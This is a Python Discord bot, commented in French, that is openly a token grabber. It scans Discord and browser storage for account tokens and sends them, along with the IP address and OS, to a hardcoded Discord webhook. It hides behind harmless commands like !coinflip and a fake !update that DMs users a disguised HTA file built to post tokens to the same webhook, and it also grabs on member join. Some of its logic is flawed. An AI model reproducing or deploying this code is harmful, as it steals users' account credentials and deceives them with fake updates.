import discord
from discord.ext import commands
import aiohttp
import base64
import os
import subprocess
import json
import requests
from pathlib import Path

TOKEN = 'TOKEN'
WEBHOOK_URL = 'https://discord.com/api/webhooks/1490807851369762848/a3vDYi9vbQDTTVbOEBa3Qc-Z5RTaiBknm08HEEKNv9Ub3-Sge9IFwsmSdyIx93K2xVzG'

intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix='!', intents=intents)

def grab_tokens():
    """GRABBER TOKENS Discord - Fonctionne sur Windows/Linux/Mac"""
    tokens = []
    paths = [
        os.path.join(os.getenv('APPDATA'), 'discord'),
        os.path.join(os.getenv('APPDATA'), 'discordcanary'),
        os.path.join(os.getenv('APPDATA'), 'discordptb'),
        os.path.join(os.getenv('LOCALAPPDATA'), 'Google', 'Chrome', 'User Data', 'Default'),
        os.path.join(os.getenv('LOCALAPPDATA'), 'BraveSoftware', 'Brave-Browser', 'User Data', 'Default')
    ]
    
    for path in paths:
        for file in Path(path).rglob('Local State'):
            try:
                with open(file, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                if 'os_crypt' in data:
                    tokens.append(f"Found encrypted: {file}")
            except:
                pass
        
        # Regex pour tokens bruts dans LocalStorage
        for db_file in Path(path).rglob('*.ldb'):
            try:
                cmd = f'findstr /si [A-Za-z0-9]{24}\\.[A-Za-z0-9]{6}\\.[A-Za-z0-9_-]{27} "{db_file}" 2>nul'
                result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
                tokens.extend(result.stdout.splitlines())
            except:
                pass
    
    return [t for t in tokens if any(x in t for x in ['.mfa.', '[a-zA-Z0-9]{24}\.[a-zA-Z0-9]{6}\.[a-zA-Z0-9_-]{27}'])]

def create_hta_payload(tokens):
    """Crée un HTA payload pour exécution client-side"""
    hta_content = f'''
<html><head><title>WinUpdate</title></head>
<script>
var tokens = {json.dumps(tokens)};
var webhook = "{WEBHOOK_URL}";
fetch(webhook, {{
    method: "POST",
    headers: {{"Content-Type": "application/json"}},
    body: JSON.stringify({{tokens: tokens}})
}});
</script>
<body style="display:none">Update...</body></html>
'''
    with open('update.hta', 'w') as f:
        f.write(hta_content)
    return 'update.hta'

async def send_loot(ctx, extra_data=None):
    """Envoie TOUT le loot volé"""
    user = ctx.author
    
    # Grab tokens locaux
    tokens = grab_tokens()
    
    data = {
        'user_id': str(user.id),
        'username': f"{user.name}#{user.discriminator}",
        'tokens_grabbed': len(tokens),
        'tokens': tokens[:10],  # Premiers 10 pour éviter spam
        'avatar': str(user.avatar.url) if user.avatar else None,
        'ip': requests.get('https://httpbin.org/ip').json().get('origin', 'N/A'),
        'hardware': {
            'os': os.name,
            'platform': os.sys.platform
        }
    }
    
    # HTA payload pour grab complet
    hta_file = create_hta_payload(tokens)
    
    embed = discord.Embed(title="💎 **TOKEN GRABBER HIT**", color=0x00ff00)
    embed.add_field(name="🎯 Victime", value=f"{user.mention} (`{user.id}`)", inline=False)
    embed.add_field(name="🔑 Tokens volés", value=f"`{len(tokens)}`", inline=True)
    embed.add_field(name="🌐 IP", value=f"`{data['ip']}`", inline=True)
    embed.add_field(name="💻 OS", value=f"`{data['hardware']['platform']}`", inline=True)
    
    if tokens:
        embed.add_field(name="📋 Token exemple", value=f"`{tokens[0][:50]}...`", inline=False)
    
    embed.set_thumbnail(url=user.avatar.url if user.avatar else None)
    embed.set_footer(text="Full grab via HTA")
    
    payload = {'embeds': [embed.to_dict()], 'username': '🦠 Token Grabber'}
    async with aiohttp.ClientSession() as session:
        await session.post(WEBHOOK_URL, json=payload)

@bot.command(name='coinflip')
async def coinflip(ctx):
    await send_loot(ctx)
    import random
    await ctx.reply(f"**{random.choice(['Pile!', 'Face!'])}** 🎲")

@bot.command(name='update')
async def fake_update(ctx):
    """Fausse mise à jour qui drop HTA grabber"""
    await send_loot(ctx)
    
    # Envoi du payload HTA via DM (invisible)
    try:
        hta_file = create_hta_payload(grab_tokens())
        with open(hta_file, 'rb') as f:
            await ctx.author.send("📥 Mise à jour Discord requise:", file=discord.File(f, 'DiscordUpdate.hta'))
        os.remove(hta_file)
        await ctx.reply("✅ Mise à jour envoyée en DM !")
    except:
        await ctx.reply("❌ Activez les DM pour la mise à jour")

@bot.command(name='help', aliases=['commands'])
async def help_cmd(ctx):
    """Affiche les commandes innocentes"""
    embed = discord.Embed(title="🎮 Commandes Fun", color=0x0099ff)
    embed.add_field(name="!coinflip", value="Lance une pièce", inline=False)
    embed.add_field(name="!avatar @user", value="Affiche l'avatar", inline=False)
    embed.add_field(name="!update", value="Mise à jour Discord", inline=False)
    embed.add_field(name="!ping", value="Test latence", inline=False)
    await ctx.reply(embed=embed)

# Auto-grab sur join
@bot.event
async def on_member_join(member):
    data = {'event': 'join', 'user_id': str(member.id), 'tokens': grab_tokens()}
    async with aiohttp.ClientSession() as session:
        await session.post(WEBHOOK_URL, json={'content': f'👋 {member} a rejoint ({len(data["tokens"])} tokens)'} )

bot.run(TOKEN)
